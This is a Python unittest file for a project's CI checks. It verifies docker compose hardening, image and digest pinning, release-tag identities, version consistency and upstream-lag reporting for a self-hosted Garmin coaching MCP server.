    services["app"]["environment"].update(DATABASE_URL=url, POSTGRES_PASSWORD="")
    services["db"] = dict(
        common,
        image=PGVECTOR,
        networks={"history": None},
        cap_add=["CHOWN", "DAC_OVERRIDE", "FOWNER", "SETGID", "SETUID"],
        environment={"POSTGRES_USER": "coach", "POSTGRES_DB": "coach", "POSTGRES_PASSWORD": "stub"},
        volumes=[{"type": "volume", "source": "history-db", "target": "/var/lib/postgresql/data"}],
    )
    services["worker"] = dict(
        common,
        build=dict(build),
        networks={"default": None, "history": None},
        environment={
            "ROLE": "worker",
            "HISTORY_SEARCH": "on",
            "DATABASE_URL": url,
            "GARMIN_AUTH": "full",
            "HISTORY_TOKEN_KEY": "stub",
        },
        volumes=[{"type": "volume", "source": "worker-data", "target": "/data"}],
    )
    services["scheduler"] = dict(
        common,
        build=dict(build),
        networks={"history": None},
        environment={"ROLE": "enqueue", "HISTORY_SEARCH": "on", "DATABASE_URL": url},
    )
    networks = {"default": {"name": "p_default"}, "history": {"name": "p_history", "internal": True}}
    return {"services": services, "networks": networks}


class HistoryComposeRules(unittest.TestCase):
    """history_problems: compose.history.yaml's database, worker and scheduler, in both HTTPS modes."""

    def setUp(self):
        self.cc = load()

    def test_the_good_shapes_pass(self):
        for mode in ("tunnel", "domain"):
            with self.subTest(mode=mode):
                self.assertEqual(self.cc.history_problems(resolved_history(mode), mode), [])

    def one(self, config, mode, want):
        problems = self.cc.history_problems(config, mode)
        self.assertEqual(len(problems), 1, problems)
        self.assertIn(want, problems[0])

    def test_no_port_and_the_service_settings(self):
        cases = (
            ("ports", [{"target": 5432, "published": "5432", "protocol": "tcp"}], "publishes a port"),
            ("restart", "always", "restart is 'always'"),
            ("security_opt", [], "no-new-privileges"),
            ("cap_drop", None, "must drop every capability but"),
            (
                "cap_add",
                ["CHOWN", "DAC_OVERRIDE", "FOWNER", "KILL", "NET_RAW", "SETGID", "SETUID"],
                "must drop every capability but",
            ),
            ("logging", {"driver": "local"}, "logs are not rotated"),
            ("network_mode", "host", "network_mode"),
            ("volumes", [{"type": "volume", "source": "coach-data", "target": "/data"}], "coach-data"),
        )
        for name in ("db", "worker", "scheduler"):
            for key, value, want in cases:
                if name == "db" and key == "volumes":
                    continue
                with self.subTest(service=name, key=key):
                    config = resolved_history("tunnel")
                    config["services"][name][key] = value
                    self.one(config, "tunnel", want)
                    self.assertIn(f" {name}: ", self.cc.history_problems(config, "tunnel")[0])

    def test_the_database_stays_inside(self):
        config = resolved_history("domain")
        config["services"]["db"]["networks"] = {"default": None, "history": None}
        problems = self.cc.history_problems(config, "domain")
        self.assertEqual(len(problems), 2, problems)
        self.assertIn("db: on default, which is not internal", problems[0])
        self.assertIn("db: shares default with the edge", problems[1])
        config = resolved_history("tunnel")
        config["networks"]["history"].pop("internal")
        problems = self.cc.history_problems(config, "tunnel")
        self.assertEqual(len(problems), 2, problems)  # db and scheduler both lose their only network's guard
        self.assertIn("db: on history, which is not internal", problems[0])
        config = resolved_history("tunnel")
        config["services"]["db"]["image"] = "pgvector/pgvector:0.8.7-pg17"
        self.one(config, "tunnel", "db: image 'pgvector/pgvector:0.8.7-pg17' is not")
        config = resolved_history("tunnel")
        config["services"]["db"]["volumes"] = [
            {"type": "bind", "source": "/srv/pg", "target": "/var/lib/postgresql/data"}
        ]
        self.one(config, "tunnel", "db: no named volume")
        config = resolved_history("tunnel")
        config["services"]["db"]["environment"]["OWNER_SECRET"] = "x"
        self.one(config, "tunnel", "db: gets OWNER_SECRET")

    def test_worker_and_scheduler_get_none_of_the_apps_settings(self):
        for name in ("worker", "scheduler"):
            for setting in ("OWNER_SECRET", "MCP_BEARER_TOKEN", "PLAN_TOOLS"):
                with self.subTest(service=name, setting=setting):
                    config = resolved_history("tunnel")
                    config["services"][name]["environment"][setting] = "x"
                    self.one(config, "tunnel", f"{name}: gets {setting}")
        config = resolved_history("tunnel")
        config["services"]["scheduler"]["environment"]["GARMIN_AUTH"] = "full"
        self.one(config, "tunnel", "scheduler: gets GARMIN_AUTH; it never calls Garmin")
        config = resolved_history("tunnel")
        config["services"]["scheduler"]["networks"] = {"default": None, "history": None}
        self.one(config, "tunnel", "scheduler: on default, which is not internal")

    def test_roles_and_the_database_url(self):
        config = resolved_history("tunnel")
        config["services"]["scheduler"]["environment"]["ROLE"] = "worker"
        self.one(config, "tunnel", "scheduler: ROLE is 'worker'")
        config = resolved_history("tunnel")
        config["services"]["app"]["environment"].pop("POSTGRES_PASSWORD")
        self.one(config, "tunnel", "app: POSTGRES_PASSWORD is not emptied")
        config = resolved_history("tunnel")
        config["services"]["app"]["networks"] = {"default": None}
        problems = self.cc.history_problems(config, "tunnel")
        self.assertEqual(problems, ["tunnel mode with history: app: shares no network with db"])
        config = resolved_history("tunnel")
        config["services"]["worker"]["environment"]["DATABASE_URL"] = "postgresql://coach:x@elsewhere:5432/coach"
        self.one(config, "tunnel", "worker: DATABASE_URL does not point at the db service")
        config = resolved_history("tunnel")
        del config["services"]["scheduler"]
        self.one(config, "tunnel", "no scheduler service")

    def test_pgvector_pins(self):
        compose = f"  db:\n    image: {PGVECTOR}\n"
        workflow = f"      postgres:\n        image: {PGVECTOR}\n"
        smoke = f'PG_IMAGE="${{SMOKE_PG_IMAGE:-{PGVECTOR}}}"\n'
        self.assertEqual(self.cc.pgvector_pin_problems(compose, workflow, smoke), [])
        problems = self.cc.pgvector_pin_problems(compose, workflow.replace("0.8.7", "0.8.1"), smoke)
        self.assertEqual(len(problems), 1, problems)
        self.assertIn("ci.yml uses 0.8.1-pg17@sha256:", problems[0])
        self.assertTrue(problems[0].endswith("; change them together"), problems[0])
        # Security review S10: the tag alone is not enough, in either place.
        for bare_workflow, bare_smoke in (
            (workflow.split("@")[0] + "\n", smoke),
            (workflow, 'PG_IMAGE="${SMOKE_PG_IMAGE:-pgvector/pgvector:0.8.7-pg17}"\n'),
        ):
            problems = self.cc.pgvector_pin_problems(compose, bare_workflow, bare_smoke)
            self.assertEqual(len(problems), 1, problems)
            self.assertIn("uses 0.8.7-pg17; change them together", problems[0])
        problems = self.cc.pgvector_pin_problems("  db:\n    image: pgvector/pgvector:0.8.7-pg17\n", workflow, smoke)
        self.assertIn("cannot read one pgvector", problems[0])

    def test_the_repository_pins_are_equal(self):
        self.assertEqual(
            self.cc.pgvector_pin_problems(
                self.cc.read(self.cc.COMPOSE_HISTORY), self.cc.read(self.cc.WORKFLOW), self.cc.read(self.cc.CI_SMOKE)
            ),
            [],
        )


IMAGE = "ghcr.io/ivgenich/coach-mcp-for-garmin"


class SourceRules(unittest.TestCase):
    """source_problems: the published image at one exact version by default; a build only with a build file."""

    def setUp(self):
        self.cc = load()

    def image_mode(self, history):
        services = resolved_history("tunnel")["services"] if history else resolved_services("tunnel")
        for name in ("app", "worker", "scheduler") if history else ("app",):
            services[name].pop("build", None)
            services[name]["image"] = IMAGE + ("-history" if history else "") + ":1.2.2"
        return services

    def build_mode(self, history):
        services = resolved_history("tunnel")["services"] if history else resolved_services("tunnel")
        if not history:
            services["app"]["build"] = {"context": "/x", "dockerfile": "Dockerfile"}
        return services

    def one(self, services, source, history, want):
        problems = self.cc.source_problems(services, "tunnel mode", source, history)
        self.assertEqual(len(problems), 1, problems)
        self.assertIn(want, problems[0])

    def test_the_good_shapes_pass(self):
        for history in (False, True):
            with self.subTest(history=history):
                self.assertEqual(self.cc.source_problems(self.image_mode(history), "t", "image", history), [])
                self.assertEqual(self.cc.source_problems(self.build_mode(history), "t", "build", history), [])

    def test_the_image_is_the_published_one_at_an_exact_version(self):
        for bad in (
            IMAGE + ":latest",
            IMAGE,
            IMAGE + ":1.2",
            IMAGE + ":1",
            "ghcr.io/someone/else:1.2.2",
            IMAGE + "-history:1.2.2",
            IMAGE + ":1.2.2-rc.1",
            "coach-mcp-for-garmin:1.2.2",
            None,
        ):
            with self.subTest(image=bad):
                services = self.image_mode(False)
                services["app"]["image"] = bad
                self.one(services, "image", False, "app: image " + repr(bad) + " is not " + IMAGE + ":X.Y.Z")
        services = self.image_mode(True)
        services["worker"]["image"] = IMAGE + ":1.2.2"  # the server image has no history packages
        self.one(services, "image", True, "worker: image")

    def test_image_mode_never_builds(self):
        services = self.image_mode(False)
        services["app"]["build"] = {"context": "/x"}
        self.one(services, "image", False, "app: has a build; a failed pull would quietly build instead")

    def test_build_mode_builds_and_names_no_image(self):
        services = self.build_mode(False)
        services["app"]["image"] = IMAGE + ":1.2.2"
        self.one(services, "build", False, "app: still names the image")
        services = self.build_mode(False)
        del services["app"]["build"]
        self.one(services, "build", False, "app: not built from the checkout")
        services = self.build_mode(True)
        services["scheduler"]["build"]["args"] = {}
        self.one(services, "build", True, "scheduler: not built with the build argument HISTORY=1")
        services = self.build_mode(False)
        services["app"]["build"]["args"] = {"HISTORY": "1"}
        self.one(services, "build", False, "app: built with HISTORY, without compose.history.yaml")

    def test_the_compose_file_lines_are_setup_shs(self):
        line = self.cc.compose_file_line
        self.assertEqual(line("tunnel", False, "image"), "")
        self.assertEqual(line("domain", True, "image"), "compose.yaml:compose.caddy.yaml:compose.history.yaml")
        self.assertEqual(line("tunnel", False, "build"), "compose.yaml:compose.build.yaml")
        self.assertEqual(
            line("domain", True, "build"),
            "compose.yaml:compose.caddy.yaml:compose.history.yaml:compose.history-build.yaml",
        )
        # scripts/setup.sh writes the same lines (compose_file_for), in the same order.
        setup = self.cc.read(os.path.join(ROOT, "scripts", "setup.sh"))
        for name in ('BUILD_FILE="compose.build.yaml"', 'HISTORY_BUILD_FILE="compose.history-build.yaml"'):
            self.assertIn(name, setup)


class ImagePins(unittest.TestCase):
    """compose_image_pins: both compose files name the published images once, at one exact version."""

    def setUp(self):
        self.cc = load()
        self.compose = "services:\n  app:\n    image: ${COACH_IMAGE:-" + IMAGE + ":1.2.2}\n"
        self.history = "x-history-image: &history-image ${COACH_HISTORY_IMAGE:-" + IMAGE + "-history:1.2.2}\n"

    def test_the_repository_files_pass(self):
        version, problems = self.cc.repo_image_pins()
        self.assertEqual(problems, [])
        self.assertRegex(version, r"^\d+\.\d+\.\d+$")

    def test_one_exact_version_in_both(self):
        self.assertEqual(self.cc.compose_image_pins(self.compose, self.history), ("1.2.2", []))
        version, problems = self.cc.compose_image_pins(self.compose, self.history.replace("1.2.2", "1.2.3"))
        self.assertEqual(version, "")
        self.assertIn("compose.yaml pins the image at 1.2.2 but compose.history.yaml at 1.2.3", problems[0])

    def test_latest_a_floating_tag_a_bare_name_or_no_variable_fail(self):
        for bad in (":latest}", ":1.2}", "}", ":1.2.2-rc.1}", ":1.2.2@sha256:" + "a" * 64 + "}"):
            with self.subTest(tag=bad):
                version, problems = self.cc.compose_image_pins(self.compose.replace(":1.2.2}", bad), self.history)
                self.assertEqual(version, "")
                self.assertIn("compose.yaml must name the published image once", problems[0])
        fixed = "services:\n  app:\n    image: " + IMAGE + ":1.2.2\n"  # COACH_IMAGE could not pin a digest
        self.assertTrue(self.cc.compose_image_pins(fixed, self.history)[1])
        twice = self.compose + "  other:\n    image: ghcr.io/someone/else:1\n"
        self.assertTrue(self.cc.compose_image_pins(twice, self.history)[1])
        # A comment may name the registry; only the file's own lines count.
        self.assertEqual(
            self.cc.compose_image_pins("# ghcr.io/x/y:latest\n" + self.compose, self.history), ("1.2.2", [])
        )


class DependabotCompose(unittest.TestCase):
    """dependabot.yml reads the compose files at the top, and every image there is one it can bump and keep pinned."""

    def test_the_docker_compose_entry(self):
        with open(os.path.join(ROOT, ".github", "dependabot.yml"), encoding="utf-8") as f:
            text = f.read()
        entries = re.split(r"(?m)^  - package-ecosystem: ", text)[1:]
        compose = [e for e in entries if e.startswith("docker-compose\n")]
        self.assertEqual(len(compose), 1, "one docker-compose entry")
        entry = compose[0]
        self.assertRegex(entry, r'(?m)^    directory: "/"$')
        self.assertRegex(entry, r"(?m)^    cooldown:\n      default-days: 14$")
        self.assertRegex(entry, r'(?m)^    ignore:\n      - dependency-name: "ivgenich/\*"$')

    def test_every_root_compose_image_is_ours_or_pinned_by_digest(self):
        own = re.compile(r"^\$\{COACH(?:_HISTORY)?_IMAGE:-ghcr\.io/ivgenich/coach-mcp-for-garmin(?:-history)?:[^}]+\}$")
        pinned = re.compile(r"^[a-z0-9][a-z0-9./-]*:[A-Za-z0-9._-]+@sha256:[0-9a-f]{64}$")
        paths = sorted(p for p in os.listdir(ROOT) if re.fullmatch(r"compose(?:\.[\w-]+)?\.ya?ml", p))
        self.assertIn("compose.history.yaml", paths)
        seen = 0
        for name in paths:
            with open(os.path.join(ROOT, name), encoding="utf-8") as f:
                for line in f:
                    match = re.match(r"^\s*(?:image|x-history-image):\s*(?:&[\w-]+\s+)?(.+?)\s*$", line)
                    if not match or match.group(1) in ("!reset null", "*history-image"):
                        continue
                    seen += 1
                    with self.subTest(file=name, image=match.group(1)):
                        self.assertTrue(own.match(match.group(1)) or pinned.match(match.group(1)))
        self.assertGreaterEqual(seen, 5)


class Identity(unittest.TestCase):
    """identity: the release tag and its commit carry a GitHub noreply identity in UTC (release-image.yml)."""

    NOREPLY = "1+someone@users.noreply.github.com"
    PERSONAL = "someone@example.com"

    def setUp(self):
        self.cc = load()

    def test_a_clean_release_passes(self):
        commit = [self.NOREPLY, self.NOREPLY, "+0000", "+0000"]
        self.assertEqual(self.cc.identity_problems(commit, [f"<{self.NOREPLY}>", "+0000"], "v1.2.4"), [])

    def test_a_personal_address_or_a_local_offset_fails_without_echoing_the_address(self):
        cases = {
            "the commit's author is not": [self.PERSONAL, self.NOREPLY, "+0000", "+0000"],
            "the commit's committer is not": [self.NOREPLY, "noreply@github.com", "+0000", "+0000"],
            "the commit's author's date is not in UTC": [self.NOREPLY, self.NOREPLY, "+0200", "+0000"],
            "the commit's committer's date is not in UTC": [self.NOREPLY, self.NOREPLY, "+0000", "-0500"],
        }
        for want, commit in cases.items():
            with self.subTest(want=want):
                problems = self.cc.identity_problems(commit, [self.NOREPLY, "+0000"], "v1.2.4")
                self.assertEqual(len(problems), 2, problems)
                self.assertIn(want, problems[0])
                self.assertIn("build the release commit locally", problems[1])
                self.assertNotIn(self.PERSONAL, "\n".join(problems))
        ok = [self.NOREPLY, self.NOREPLY, "+0000", "+0000"]
        problems = self.cc.identity_problems(ok, [f"<{self.PERSONAL}>", "+0100"], "v1.2.4")
        self.assertEqual(len(problems), 3, problems)
        self.assertIn("the tag v1.2.4's tagger is not a GitHub noreply address", problems[0])
        self.assertIn("the tag v1.2.4's tagger's date is not in UTC", problems[1])
        self.assertNotIn(self.PERSONAL, "\n".join(problems))

    def test_a_lightweight_tag_fails(self):
        problems = self.cc.identity_problems([self.NOREPLY, self.NOREPLY, "+0000", "+0000"], None, "v1.2.4")
        self.assertIn("the tag v1.2.4 is not an annotated tag", problems[0])

    def test_release_check_shares_the_rule(self):
        """ci-checks.py identity and release-check.py R6 read one rule, scripts/release_identity.py, and neither
        writes its own copy of the address or the offset."""
        rule = self.cc.is_noreply
        self.assertEqual(rule.__module__, "release_identity")
        self.assertTrue(rule(f"<{self.NOREPLY}>") and rule(self.NOREPLY.upper()))
        self.assertFalse(rule(self.PERSONAL))
        self.assertTrue(self.cc.is_utc(" +0000\n"))
        self.assertFalse(self.cc.is_utc("+0100"))
        for name in ("ci-checks.py", "release-check.py"):
            with open(os.path.join(ROOT, "scripts", name), encoding="utf-8") as f:
                code = f.read()
            with self.subTest(script=name):
                self.assertIn("from release_identity import", code)
                self.assertNotIn('NOREPLY = "', code)
                self.assertNotIn(".endswith(NOREPLY)", code)

    @unittest.skipUnless(shutil.which("git"), "needs git on PATH")
    def test_reads_the_commit_and_the_tag_from_git(self):
        with tempfile.TemporaryDirectory() as repo:
            env = {
                **os.environ,
                "GIT_CONFIG_GLOBAL": os.devnull,
                "GIT_CONFIG_NOSYSTEM": "1",
                "TZ": "UTC",
                "GIT_AUTHOR_NAME": "a",
                "GIT_AUTHOR_EMAIL": self.NOREPLY,
                "GIT_AUTHOR_DATE": "2026-12-05T10:00:00+0000",
                "GIT_COMMITTER_NAME": "a",
                "GIT_COMMITTER_EMAIL": self.NOREPLY,
                "GIT_COMMITTER_DATE": "2026-12-05T10:00:00+0200",
            }

            def git(*args):
                return subprocess.run(
                    ["git", "-C", repo, *args], check=True, env=env, capture_output=True, text=True
                ).stdout.strip()

            git("init", "-q")
            git("commit", "-q", "--allow-empty", "-m", "Release 9.9.9")
            git("tag", "-a", "v9.9.9", "-m", "v9.9.9")
            git("tag", "v9.9.8")
            sha = git("rev-parse", "HEAD")
            with mock.patch.object(self.cc, "ROOT", repo):
                commit, tagger = self.cc.read_identity(sha, "v9.9.9")
                self.assertEqual(commit, [self.NOREPLY, self.NOREPLY, "+0000", "+0200"])
                self.assertEqual(tagger, [f"<{self.NOREPLY}>", "+0200"])
                self.assertEqual(self.cc.read_identity(sha, "v9.9.8")[1], None)
                self.assertEqual(len(self.cc.identity_problems(commit, tagger, "v9.9.9")), 3)


class PyprojectVersion(unittest.TestCase):
    """version: pyproject.toml's [project].version equals ext/version.py's VERSION."""

    def setUp(self):
        self.cc = load()

    def test_the_project_tables_version_is_read_and_no_other(self):
        read = self.cc.pyproject_version
        self.assertEqual(read('[project]\nname = "x"\nversion = "1.2.3"\n\n[tool.coverage.run]\n'), "1.2.3")
        self.assertEqual(read('[project]\nversion = "1.2.3"  # with ext/version.py\n'), "1.2.3")
        # Only the [project] table counts: not a version under another table, nor a commented-out one.
        self.assertIsNone(read('[project]\nname = "x"\n[tool.x]\nversion = "1.2.3"\n'))
        self.assertIsNone(read('[tool.x]\nversion = "9.9.9"\n'))
        self.assertIsNone(read('[project]\n# version = "1.2.3"\n'))
        self.assertIsNone(read('[project.urls]\nversion = "1.2.3"\n'))
        self.assertEqual(read('[tool.x]\nversion = "9.9.9"\n[project]\nversion = "1.2.3"\n'), "1.2.3")

    def test_a_different_or_missing_version_is_a_problem(self):
        with tempfile.TemporaryDirectory() as tmp:
            path = os.path.join(tmp, "pyproject.toml")
            with mock.patch.object(self.cc, "PYPROJECT", path):
                (problem,) = self.cc.pyproject_problems("1.2.3")
                self.assertIn("cannot read pyproject.toml", problem)
                for text, want in (
                    ('[project]\nversion = "1.2.2"\n', "is 1.2.2, ext/version.py's VERSION is 1.2.3"),
                    ('[project]\nname = "x"\n', "has no version"),
                ):
                    with self.subTest(text=text):
                        with open(path, "w", encoding="utf-8") as f:
                            f.write(text)
                        (problem,) = self.cc.pyproject_problems("1.2.3")
                        self.assertIn(want, problem)
                with open(path, "w", encoding="utf-8") as f:
                    f.write('[project]\nversion = "1.2.3"\n')
                self.assertEqual(self.cc.pyproject_problems("1.2.3"), [])

    def test_the_repository_keeps_them_equal(self):
        version, problem = self.cc.read_version()
        self.assertEqual(problem, "")
        self.assertEqual(self.cc.pyproject_problems(version), [])
        with open(os.path.join(ROOT, "pyproject.toml"), encoding="utf-8") as f:
            text = f.read()
        # The local install's package (scripts/tests/test_packaging.py) needs Python 3.12 (garminconnect 0.3.22);
        # the tests and scripts still run on 3.10, and never install it.
        self.assertRegex(text, r'(?m)^requires-python = ">=3\.12"$')


class LocalInstallPins(unittest.TestCase):
    """version: the docs' uvx lines install one release tag, and on a tag push the tagged one."""

    def setUp(self):
        self.cc = load()

    def test_one_version_or_a_problem(self):
        line = "uvx --from git+https://github.com/ivgenich/coach-mcp-for-garmin@v{} coach-garmin"
        self.assertEqual(
            self.cc.local_install_pins({"a": line.format("1.4.1"), "b": line.format("1.4.1")}), ("1.4.1", [])
        )
        self.assertEqual(self.cc.local_install_pins({"a": "no line"}), ("", []))
        pinned, (problem,) = self.cc.local_install_pins({"a": line.format("1.4.1"), "b": line.format("1.4.0")})
        self.assertEqual(pinned, "")
        self.assertIn("a v1.4.1, b v1.4.0", problem)
        # The README's bundle link names the release too: it moves with the uvx lines.
        bundle = "https://github.com/ivgenich/coach-mcp-for-garmin/releases/download/v{}/coach-mcp-for-garmin.mcpb"
        both = {"a": line.format("1.4.1"), "b": bundle.format("1.4.1")}
        self.assertEqual(self.cc.local_install_pins(both), ("1.4.1", []))
        pinned, (problem,) = self.cc.local_install_pins({**both, "b": bundle.format("1.4.0")})
        self.assertEqual(pinned, "")
        self.assertIn("a v1.4.1, b v1.4.0", problem)

    def test_the_repository_names_one_and_a_tag_push_wants_it(self):
        pinned, problems = self.cc.repo_local_install_pins()
        self.assertEqual(problems, [])
        self.assertRegex(pinned, r"^\d+\.\d+\.\d+$")
        version, _ = self.cc.read_version()
        env = {"GITHUB_REF_TYPE": "tag", "GITHUB_REF_NAME": f"v{version}"}
        out = io.StringIO()
        with (
            mock.patch.dict(os.environ, env),
            mock.patch.object(self.cc, "repo_local_install_pins", return_value=("9.9.9", [])),
            redirect_stdout(out),
        ):
            code = self.cc.cmd_version(mock.Mock(print=False))
        self.assertEqual(code, 1)
        self.assertIn(f"the docs' uvx lines install v9.9.9, not v{version}", out.getvalue())


class ServerJson(unittest.TestCase):
    """version: server.json (the MCP Registry entry) names the release's version and image; its texts agree with
    the server's serverInfo and with .env.example."""

    def setUp(self):
        self.cc = load()
        with open(os.path.join(ROOT, "server.json"), encoding="utf-8") as f:
            self.entry = json.load(f)

    def write(self, path, entry):
        with open(path, "w", encoding="utf-8") as f:
            json.dump(entry, f)

    def test_a_different_version_or_image_is_a_problem(self):
        bundle = {
            "registryType": "mcpb",
            "identifier": self.cc.MCPB_URL.format(version="1.2.3"),
            "fileSha256": "a" * 64,
        }
        oci = {"registryType": "oci", "identifier": self.cc.IMAGE + ":1.2.3"}
        good = {"version": "1.2.3", "packages": [oci, bundle]}
        with tempfile.TemporaryDirectory() as tmp:
            path = os.path.join(tmp, "server.json")
            with mock.patch.object(self.cc, "SERVER_JSON", path):
                (problem,) = self.cc.server_json_problems("1.2.3")
                self.assertIn("cannot read server.json", problem)
                with open(path, "w", encoding="utf-8") as f:
                    f.write("{")
                (problem,) = self.cc.server_json_problems("1.2.3")
                self.assertIn("cannot read server.json", problem)
                self.write(path, good)
                self.assertEqual(self.cc.server_json_problems("1.2.3"), [])
                for entry, want in (
                    ({**good, "version": "1.2.2"}, "server.json's version is 1.2.2"),
                    (
                        {**good, "packages": [{**oci, "identifier": self.cc.IMAGE + ":1.2.2"}, bundle]},
                        "it names " + self.cc.IMAGE + ":1.2.2",
                    ),
                    (
                        {**good, "packages": [{**oci, "identifier": self.cc.IMAGE + ":latest"}, bundle]},
                        ":latest",
                    ),
                    ({**good, "packages": [bundle]}, "OCI package, " + self.cc.IMAGE + ":1.2.3; it names none"),
                    ({**good, "packages": [oci, oci, bundle]}, "must name one OCI package"),
                    ({**good, "packages": [oci]}, "mcpb package, https://github.com/"),
                    ({**good, "packages": [oci, bundle, bundle]}, "must name one mcpb package"),
                    (
                        {**good, "packages": [oci, {**bundle, "identifier": self.cc.MCPB_URL.format(version="1.2.2")}]},
                        "/v1.2.2/coach-mcp-for-garmin.mcpb",
                    ),
                    ({**good, "packages": [oci, {**bundle, "fileSha256": "A" * 64}]}, "64 lowercase hex"),
                    ({**good, "packages": [oci, {k: v for k, v in bundle.items() if k != "fileSha256"}]}, "fileSha256"),
                ):
                    with self.subTest(want=want):
                        self.write(path, entry)
                        (problem,) = self.cc.server_json_problems("1.2.3")
                        self.assertIn(want, problem)

    def test_the_repository_keeps_it_equal(self):
        version, problem = self.cc.read_version()
        self.assertEqual(problem, "")
        self.assertEqual(self.cc.server_json_problems(version), [])

    def test_the_entry_matches_the_server(self):
        entry = self.entry
        self.assertTrue(entry["$schema"].startswith("https://static.modelcontextprotocol.io/schemas/"))
        self.assertRegex(entry["name"], r"^[a-zA-Z0-9.-]+/[a-zA-Z0-9._-]+$")
        self.assertLessEqual(len(entry["description"]), 100)
        with open(os.path.join(ROOT, "ext", "launch.py"), encoding="utf-8") as f:
            launch = f.read()
        constants = dict(re.findall(r'(?m)^(SERVER_TITLE|SERVER_URL) = "([^"]*)"$', launch))
        self.assertEqual(entry["title"], constants["SERVER_TITLE"])
        self.assertEqual(entry["websiteUrl"], constants["SERVER_URL"])
        self.assertEqual(entry["repository"], {"url": constants["SERVER_URL"], "source": "github"})
        self.assertEqual(entry["name"], "io.github." + constants["SERVER_URL"].split("github.com/", 1)[1])
        # Every person deploys their own server: there is no shared hosted one, so no remotes, only the image.
        self.assertNotIn("remotes", entry)

    def test_the_variables_are_the_servers(self):
        (package,) = [p for p in self.entry["packages"] if p["registryType"] == "oci"]
        env = {v["name"]: v for v in package["environmentVariables"]}
        with open(os.path.join(ROOT, ".env.example"), encoding="utf-8") as f:
            example = f.read()
        # .env.example's required settings are required here too, and every name here is a real setting.
        required = set(re.findall(r"(?m)^# Required\b(?:[^\n]*\n#[^\n]*)*\n([A-Z_]+)=", example))
        self.assertEqual(required, {"OWNER_SECRET", "GARMIN_AUTH", "REPORT_TZ"})
        for name, var in env.items():
            with self.subTest(name=name):
                self.assertRegex(example, r"(?m)^#? ?%s=" % name)
                if name in required:
                    self.assertTrue(var.get("isRequired"))
        self.assertLessEqual(required, set(env))
        # GARMIN_AUTH has no default: the server refuses to start without it (README, "Garmin modes").
        self.assertNotIn("default", env["GARMIN_AUTH"])
        self.assertEqual(env["GARMIN_AUTH"]["choices"], ["full", "key"])
        self.assertTrue(env["OWNER_SECRET"].get("isSecret"))
        self.assertNotIn("default", env["REPORT_TZ"])

    def test_the_bundle_entry_asks_what_its_manifest_asks(self):
        """The mcpb package: stdio, and the settings the bundle's manifest asks for (packaging/mcpb/manifest.json),
        with the same required and secret marks; GARMIN_AUTH as in the image's entry."""
        (package,) = [p for p in self.entry["packages"] if p["registryType"] == "mcpb"]
        self.assertEqual(package["transport"], {"type": "stdio"})
        self.assertIn("mcp", package["identifier"])
        with open(os.path.join(ROOT, "packaging", "mcpb", "manifest.json"), encoding="utf-8") as f:
            manifest = json.load(f)
        users = manifest["user_config"]
        env = {v["name"]: v for v in package["environmentVariables"]}
        self.assertEqual(set(env), set(manifest["server"]["mcp_config"]["env"]))
        for name, var in env.items():
            with self.subTest(name=name):
                self.assertEqual(var["isRequired"], users[name.lower()]["required"])
                self.assertEqual(var.get("isSecret", False), users[name.lower()].get("sensitive", False))
        self.assertEqual(env["GARMIN_AUTH"]["choices"], ["full", "key"])
        self.assertNotIn("default", env["GARMIN_AUTH"])


class UpstreamLag(unittest.TestCase):
    """upstream-lag: canned answers of GitHub's compare API and PyPI; no request leaves the machine."""

    def setUp(self):
        self.cc = load()
        self.now = self.cc.dt.datetime(2026, 12, 7, 5, 17, tzinfo=self.cc.dt.timezone.utc)

    def compare(self, ahead=2, days_old=(10, 3), files=("README.md",), behind=0, status=None):
        commits = [
            {
                "commit": {
                    "committer": {"date": (self.now - self.cc.dt.timedelta(days=d)).strftime("%Y-%m-%dT%H:%M:%SZ")}
                }
            }
            for d in days_old
        ]
        return {
            "status": status or ("identical" if not ahead and not behind else "ahead"),
            "ahead_by": ahead,
            "behind_by": behind,
            "commits": commits if ahead else [],
            "files": [{"filename": f} for f in files] if ahead else [],
        }

    def run_cmd(self, compare, pypi=None, max_days=30):
        calls = []
        # PyPI answers with constraints.txt's own pin unless a test says otherwise, so a garminconnect bump
        # does not turn these tests into a lag warning.
        pinned = self.cc.constraints().get("garminconnect")

        def fetch(url, token=""):
            calls.append(url)
            answer = (
                compare
                if urllib.parse.urlsplit(url).hostname == "api.github.com"
                else (pypi or {"info": {"version": pinned}})
            )
            if isinstance(answer, Exception):
                raise answer
            return answer

        with tempfile.TemporaryDirectory() as tmp:
            summary = os.path.join(tmp, "summary.md")
            out = io.StringIO()
            with redirect_stdout(out):
                code = self.cc.cmd_upstream_lag(
                    mock.Mock(max_days=max_days, summary=summary), fetch=fetch, now=self.now
                )
            with open(summary, encoding="utf-8") as f:
                written = f.read()
        ref = self.cc.dockerfile_ref(self.cc.read(self.cc.DOCKERFILE))
        self.assertEqual(
            calls,
            [
                f"https://api.github.com/repos/Taxuspt/garmin_mcp/compare/{ref}...main",
                "https://pypi.org/pypi/garminconnect/json",
            ],
        )
        return code, out.getvalue(), written

    def test_no_lag_passes_quietly(self):
        code, out, summary = self.run_cmd(self.compare(ahead=0))
        self.assertEqual(code, 0, out)
        self.assertIn("has no commit the image lacks", out)
        self.assertNotIn("::warning", out)

    def test_recent_lag_in_files_the_image_does_not_use_is_a_warning(self):
        code, out, summary = self.run_cmd(self.compare(files=("README.md", "tests/unit/test_x.py")))
        self.assertEqual(code, 0, out)
        self.assertIn("::warning title=upstream lag::upstream garmin_mcp is 2 commit(s) ahead", out)
        self.assertIn("(oldest 10 days)", out)
        self.assertIn("none the image's hooks depend on", out)
        self.assertIn("## Upstream garmin_mcp", summary)
        self.assertIn("tests/unit/test_x.py", summary)
        self.assertIn("upstream-lag: PASS", out)

    def test_a_change_to_a_hooked_module_is_flagged_but_passes_while_recent(self):
        code, out, _ = self.run_cmd(self.compare(files=("src/garmin_mcp/__init__.py", "README.md")))
        self.assertEqual(code, 0, out)
        self.assertIn("changed: src/garmin_mcp/__init__.py", out)
        self.assertIn("src/garmin_mcp/__init__.py  <- watched", out)

    def test_an_old_lag_fails(self):
        code, out, summary = self.run_cmd(self.compare(days_old=(31, 2)))
        self.assertEqual(code, 1, out)
        self.assertIn("31 days old (over 30)", out)
        self.assertIn("31 days old", summary)
        self.assertEqual(self.run_cmd(self.compare(days_old=(30, 2)))[0], 0)  # 30 days is still within
        self.assertEqual(self.run_cmd(self.compare(days_old=(31, 2)), max_days=40)[0], 0)

    def test_moved_upstream_pins_fail_at_once(self):
        for name in ("pyproject.toml", "uv.lock"):
            with self.subTest(file=name):
                code, out, _ = self.run_cmd(self.compare(days_old=(1,), files=(name,)))
                self.assertEqual(code, 1, out)
                self.assertIn(f"upstream changed {name}: its pins moved", out)

